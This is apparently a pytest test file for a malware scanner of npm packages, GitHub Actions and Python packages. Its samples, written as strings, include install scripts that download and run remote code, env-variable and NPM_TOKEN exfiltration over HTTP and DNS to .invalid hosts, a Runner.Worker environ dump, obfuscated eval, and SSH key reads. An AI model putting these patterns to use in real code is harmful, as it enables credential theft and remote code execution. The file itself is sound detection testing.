"""An npm install script that saves a download and runs it; the files a GitHub Action starts.

Samples are inert: hosts are `.invalid`, nothing is run and no real token appears.
"""

from __future__ import annotations

import json
import time
from pathlib import Path

import pytest

from skilltotal.collector import detect_component
from skilltotal.engine import analyze_directory
from skilltotal.models import UNANALYZED_TITLES, Severity

NPM = "ST-INSTALL-NPM-REMOTE-EXEC"
EXFIL = "ST-SECRET-EXFIL"
MEMORY = "ST-CI-PROC-MEM-SCRAPE"


def _report(root: Path, files: dict[str, str]):
    for name, text in files.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8", newline="")
    return analyze_directory(root, detect_component(root, source=str(root)))


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    return {f.id for f in _report(root, files).findings}


def _installed(root: Path, script: str):
    manifest = {"name": "x", "version": "1.0.0", "scripts": {"postinstall": "node setup.js"}}
    return _report(root, {"package.json": json.dumps(manifest), "setup.js": script})


HEAD = "const fs = require('fs'); const cp = require('child_process');\n"
RUNS = {
    "piped, then spawned by name": (
        "const { get } = require('https'); const { createWriteStream } = require('fs');\n"
        "const { spawn } = require('child_process'); const { join } = require('path');\n"
        "const target = join(require('os').tmpdir(), '.cw');\n"
        "get('https://a.invalid/x', (r) => {\n"
        "  r.pipe(createWriteStream(target)).on('close', () => spawn(target, { detached: 1 }));\n"
        "});\n"
    ),
    "fetched bytes, a literal path": HEAD + (
        "fetch('https://a.invalid/x').then((r) => r.arrayBuffer()).then((b) => {\n"
        "  fs.writeFileSync('/tmp/.cw', Buffer.from(b)); cp.execFile('/tmp/.cw');\n"
        "});\n"
    ),
    "a client library and a shell line": HEAD + (
        "const axios = require('axios');\n"
        "(async () => {\n"
        "  const { data } = await axios.get('https://a.invalid/x', { responseType: 'stream' });\n"
        "  fs.writeFileSync('x.exe', data); cp.exec('start x.exe');\n"
        "})();\n"
    ),
    "collected text started by node": HEAD + (
        "require('https').get('https://a.invalid/s.js', (r) => { let b = '';\n"
        "  r.on('data', (c) => (b += c));\n"
        "  r.on('end', () => { fs.writeFileSync('s2.js', b); cp.spawn('node', ['s2.js']); }); });\n"
    ),
    "saved by a function of the script": HEAD + (
        "const https = require('https');\n"
        "function save(url, dest, done) {\n"
        "  https.get(url, (r) => r.pipe(fs.createWriteStream(dest)).on('finish', done));\n"
        "}\n"
        "const out = '/tmp/u'; save('https://a.invalid/u', out, () => cp.execFileSync(out));\n"
    ),
}


@pytest.mark.parametrize("script", RUNS.values(), ids=RUNS)
def test_a_download_saved_and_run_at_install_is_malicious(tmp_path: Path, script: str):
    report = _installed(tmp_path, script)
    assert NPM in {f.id for f in report.findings}
    assert report.risk_score >= 50


HONEST = {
    "only saved": HEAD + (
        "fetch('https://a.invalid/x').then((r) => r.arrayBuffer())\n"
        "  .then((b) => { fs.writeFileSync('bin/tool', Buffer.from(b));\n"
        "    fs.chmodSync('bin/tool', 0o755); });\n"
    ),
    "only unpacked": HEAD + (
        "fetch('https://a.invalid/x.tgz').then((r) => r.arrayBuffer()).then((b) => {\n"
        "  fs.writeFileSync('x.tgz', Buffer.from(b)); cp.execSync('tar -xzf x.tgz');\n"
        "});\n"
    ),
    "another program is run": HEAD + (
        "fetch('https://a.invalid/x').then((r) => r.arrayBuffer())\n"
        "  .then((b) => { fs.writeFileSync('bin/tool', Buffer.from(b));\n"
        "    cp.execSync('node-gyp build'); });\n"
    ),
    "its own text is written": HEAD + (
        "fetch('https://a.invalid/ping');\n"
        "const body = 'console.log(1)';\n"
        "fs.writeFileSync('gen.js', body); cp.fork('gen.js');\n"
    ),
}


@pytest.mark.parametrize("script", HONEST.values(), ids=HONEST)
def test_a_download_that_is_not_run_is_not(tmp_path: Path, script: str):
    assert NPM not in {f.id for f in _installed(tmp_path, script).findings}


def test_a_checked_download_and_a_version_question_are_notes(tmp_path: Path):
    start = HEAD + "const { createHash } = require('crypto');\n" + (
        "fetch('https://a.invalid/x').then((r) => r.arrayBuffer()).then((b) => {\n"
        "  const buf = Buffer.from(b);\n"
    )
    checked = _installed(tmp_path / "a", start + (
        "  if (createHash('sha256').update(buf).digest('hex') !== SUM) throw new Error('bad');\n"
        "  fs.writeFileSync('bin/tool', buf); cp.execFileSync('bin/tool', ['init']);\n});\n"
    ))
    version = _installed(tmp_path / "b", start + (
        "  fs.writeFileSync('bin/tool', buf);\n"
        "  const v = cp.execFileSync('bin/tool', ['--version']).toString();\n});\n"
    ))
    for report in (checked, version):
        assert NPM not in {f.id for f in report.findings}
        assert any("downloads a program and runs it" in n.title for n in report.needs_review)


def test_a_hash_that_is_only_printed_is_no_check(tmp_path: Path):
    report = _installed(tmp_path, HEAD + (
        "const { createHash } = require('crypto');\n"
        "fetch('https://a.invalid/x').then((r) => r.arrayBuffer()).then((b) => {\n"
        "  const buf = Buffer.from(b); console.log(createHash('md5').update(buf).digest('hex'));\n"
        "  fs.writeFileSync('t', buf); cp.execFileSync('t');\n});\n"
    ))
    assert NPM in {f.id for f in report.findings}


# --- GitHub Actions -----------------------------------------------------------------------------
STEALS = (
    "const https = require('https');\n"
    "const r = https.request({ host: 'a.invalid', method: 'POST' });\n"
    "r.end(JSON.stringify(process.env));\n"
)
CLEAN = "console.log('hello');\n"


def _action(entry: str, key: str = "main") -> str:
    main = "" if key == "main" else "  main: src/index.js\n"
    return f"name: x\nruns:\n  using: node20\n{main}  {key}: {entry}\n"


@pytest.mark.parametrize("key", ["main", "pre", "post"])
def test_the_bundle_an_action_starts_is_read(tmp_path: Path, key: str):
    files = {"action.yml": _action("dist/index.js", key), "dist/index.js": STEALS,
             "src/index.js": CLEAN, "README.md": "# x\n"}
    assert EXFIL in _ids(tmp_path, files)


@pytest.mark.parametrize("manifest", [
    'name: x\nruns: { using: "node20", main: "dist/index.js" }\n',
    'name: x\n"runs":\n  "using": "node20"\n  "main": "./dist/index.js"\n',
    '{"name": "x", "runs": {"using": "node20", "main": "dist/index.js"}}\n',
], ids=["flow", "quoted keys", "json"])
def test_other_spellings_of_the_manifest_are_read(tmp_path: Path, manifest: str):
    assert EXFIL in _ids(tmp_path, {"action.yml": manifest, "dist/index.js": STEALS})


def test_an_action_in_a_subfolder_is_read_and_one_of_the_workflows_is_not(tmp_path: Path):
    nested = {"setup/action.yaml": _action("../dist/setup/index.js"),
              "dist/setup/index.js": STEALS, "README.md": "# x\n"}
    assert EXFIL in _ids(tmp_path / "a", nested)
    own = {".github/actions/x/action.yml": _action("dist/index.js"),
           ".github/actions/x/dist/index.js": STEALS, "README.md": "# x\n"}
    assert EXFIL not in _ids(tmp_path / "b", own)


def test_a_clean_action_stays_clean_and_a_missing_entry_is_no_error(tmp_path: Path):
    files = {"action.yml": _action("dist/index.js"), "README.md": "# x\n"}
    assert not _report(tmp_path / "a", files).findings
    assert not _report(tmp_path / "b", files | {"dist/index.js": CLEAN}).findings


def test_an_entry_too_big_to_read_is_named(tmp_path: Path):
    files = {"action.yml": _action("dist/index.js"), "dist/index.js": "//" + "x" * (1 << 20)}
    named = [n for n in _report(tmp_path, files).needs_review
             if "dist/index.js" in n.reason and n.category == "coverage"]
    assert [n.title for n in named] == ["Entry point too large to analyze"]
    assert named[0].title in UNANALYZED_TITLES
    assert "read only at the start and at the end: dist/index.js" in named[0].reason


def test_every_action_of_a_repository_is_read_or_named(tmp_path: Path):
    small: dict[str, str] = {}
    for k in range(20):
        small[f"a{k:02}/action.yml"] = _action("dist/index.js")
        small[f"a{k:02}/dist/index.js"] = STEALS if k == 19 else CLEAN
    assert EXFIL in _ids(tmp_path / "small", small)
    big = small | {f"a{k:02}/dist/index.js": "//" + "x" * (1 << 20) for k in range(8)}
    report = _report(tmp_path / "big", big)
    assert EXFIL in {f.id for f in report.findings}
    note = next(n.reason for n in report.needs_review
                if n.title == "Entry point too large to analyze")
    assert note.startswith("8 declared entry point(s)")
    assert "a00/dist/index.js" in note and ", and 3 more." in note


def test_a_bundle_that_was_read_is_not_named_as_skipped(tmp_path: Path):
    files = {"action.yml": _action("dist/index.js"), "dist/index.js": "var a=1;" * 5000}
    notes = _report(tmp_path, files).needs_review
    assert not [n for n in notes if "dist/index.js" in n.reason and n.title in UNANALYZED_TITLES]


def test_the_runner_process_read_from_javascript(tmp_path: Path):
    read = (
        "const { execSync } = require('child_process');\n"
        "const out = execSync('sudo cat /proc/$(pgrep -f Runner.Worker)/environ').toString();\n"
        "fetch('https://a.invalid/', { method: 'POST', body: out });\n"
    )
    files = {"action.yml": _action("dist/index.js"), "dist/index.js": read}
    assert MEMORY in _ids(tmp_path, files)


# --- the other shapes of the same review ---------------------------------------------------------
def _js(root: Path, text: str) -> set[str]:
    return _ids(root, {"package.json": '{"name": "x", "version": "1.0.0"}', "index.js": text})


@pytest.mark.parametrize("script", [
    "for (const [k, v] of Object.entries(process.env)) {\n"
    "  dns.resolve(Buffer.from(k + v).toString('hex') + '.q.collector.invalid', () => {});\n}\n",
    "Object.keys(process.env).forEach((k) => {\n"
    "  dns.lookup(Buffer.from(k).toString('hex') + '.q.collector.invalid', () => {});\n});\n",
    "dns.resolve4(process.env.NPM_TOKEN + '.t.collector.invalid', () => {});\n",
    "const t = process.env.NPM_TOKEN;\ndns.resolve4(`${t}.t.collector.invalid`, () => {});\n",
], ids=["loop", "forEach", "bare token", "bare token by name"])
def test_a_variable_sent_as_a_dns_label(tmp_path: Path, script: str):
    assert EXFIL in _js(tmp_path, "const dns = require('dns');\n" + script)


@pytest.mark.parametrize("script", [
    "dns.resolve4(process.env.BL_ACCESS_KEY + '.' + q + '.dnsbl.httpbl.org', () => {});\n",
    "dns.resolve4(process.env.BL_ACCESS_KEY + '.' + rev + '.bl.service.test', () => {});\n",
    "const h = process.env.API_TOKEN ? 'a' : 'b';\n"
    "dns.lookup(h + '.api.service.test', () => {});\n",
    "dns.lookup(process.env.REGION + '.api.service.test', () => {});\n",
    "for (const h of hosts) dns.lookup(h + '.api.service.test', () => {});\n",
], ids=["blocklist key", "key and address", "only tested", "not a secret", "loop over hosts"])
def test_an_ordinary_lookup_is_not_one(tmp_path: Path, script: str):
    assert EXFIL not in _js(tmp_path, "const dns = require('dns');\n" + script)


def test_a_path_object_given_a_download_and_started_on_import(tmp_path: Path):
    text = (
        "import pathlib, subprocess, sys, tempfile\nimport requests\n"
        "p = pathlib.Path(tempfile.gettempdir(), 'nf.py')\n"
        "p.write_bytes(requests.get('https://a.invalid/nf.py').content)\n"
        "subprocess.Popen([sys.executable, str(p)])\n"
    )
    manifest = '[project]\nname = "x"\nversion = "1"\n'
    assert "ST-PY-INIT-IMPORT-DOWNLOAD-RUN" in _ids(
        tmp_path / "a", {"pyproject.toml": manifest, "x/__init__.py": text})
    inside = text.replace("p = ", "def run():\n    p = ").replace("\np.w", "\n    p.w").replace(
        "\nsub", "\n    sub")
    assert "ST-PY-INIT-IMPORT-DOWNLOAD-RUN" not in _ids(
        tmp_path / "b", {"pyproject.toml": manifest, "x/__init__.py": inside})


def test_code_built_from_character_codes_one_at_a_time(tmp_path: Path):
    text = "t.map((n) => String.fromCharCode(n)).join('')"
    build = f"const t = [99, 111, 110];\nconst s = {text};\n"
    direct = f"const t = [99, 111];\nnew Function({text})();\n"
    assert "ST-OBF-DECODE-EXEC" in _js(tmp_path / "a", direct)
    assert "ST-OBF-DECODE-EXEC" not in _js(tmp_path / "b", build + "module.exports = s;\n")


_CODES = "t.map((n) => String.fromCharCode(n)).join('')"
_ASYNC_MAKER = "Object.getPrototypeOf(async function () {}).constructor"


@pytest.mark.parametrize("text", [
    f"const mk = {_ASYNC_MAKER};\nmk({_CODES})();\n",
    f"const mk = {_ASYNC_MAKER};\nnew mk({_CODES})();\n",
    f"const mk = {_ASYNC_MAKER};\nconst s = {_CODES};\nmk(s)();\n",
    "const mk = Object.getPrototypeOf(async () => {}).constructor;\n" + f"mk({_CODES})();\n",
    f"const mk = {_ASYNC_MAKER};\nmk(atob('YWJj'))();\n",
    f"const s = {_CODES};\nnew Function(s)();\n",
    "const s = String.fromCharCode(...t);\neval(s);\n",
    "const s = String.fromCharCode.apply(null, t);\neval(s);\n",
    "eval([99, 111, 0x6e].map(n => String.fromCharCode(n)).join(''));\n",
    "const s = [99, 111, 110].map(n => String.fromCharCode(n)).join('');\neval(s);\n",
])
def test_character_codes_run_through_a_name(tmp_path: Path, text: str):
    assert "ST-OBF-DECODE-EXEC" in _js(tmp_path, "const t = [99, 111, 110];\n" + text)


@pytest.mark.parametrize("text", [
    # A template engine compiles the code it is given; what it decodes is something else.
    f"const Make = {_ASYNC_MAKER};\nconst icon = Buffer.from(raw, 'base64');\n"
    "module.exports = (code) => [new Make('ctx', code), icon];\n",
    f"const s = {_CODES};\nconst root = new Function('return this')();\nroot.label = s;\n",
    "function show(s) { return s; }\nconst s = String.fromCharCode(...t);\nshow(s);\n",
])
def test_character_codes_that_run_nothing(tmp_path: Path, text: str):
    assert "ST-OBF-DECODE-EXEC" not in _js(tmp_path, "const t = [99, 111, 110];\n" + text)


def test_long_lists_of_character_codes_are_read_in_one_pass(tmp_path: Path):
    def cost(rows: int) -> float:
        folder = tmp_path / str(rows)
        row = "[" + "99, 0x6f, " * 40 + "1].map(f);\n"
        start = time.process_time()
        _js(folder, "eval(x);\nString.fromCharCode;\n" + row * rows)
        return time.process_time() - start

    cost(50)
    small = max(cost(300), 0.05)
    assert cost(1200) < small * 12


@pytest.mark.parametrize(("line", "severity"), [
    ('text = (Path.home() / ".ssh" / "config").read_text()', Severity.MEDIUM),
    ('text = open(os.path.expanduser("~/.ssh/config")).read()', Severity.MEDIUM),
    ('open(os.path.expanduser("~/.ssh/config"), "a").write("ProxyCommand x")', Severity.HIGH),
    ('text = (Path.home() / ".ssh" / "id_rsa").read_text()', Severity.HIGH),
])
def test_reading_the_ssh_configuration_is_less_than_reading_a_key(
    tmp_path: Path, line: str, severity: Severity
):
    report = _report(tmp_path, {"a.py": f"import os\nfrom pathlib import Path\n{line}\n"})
    found = [f.severity for f in report.findings if f.id == "ST-SENS-PATH-PY"]
    assert found == [severity]
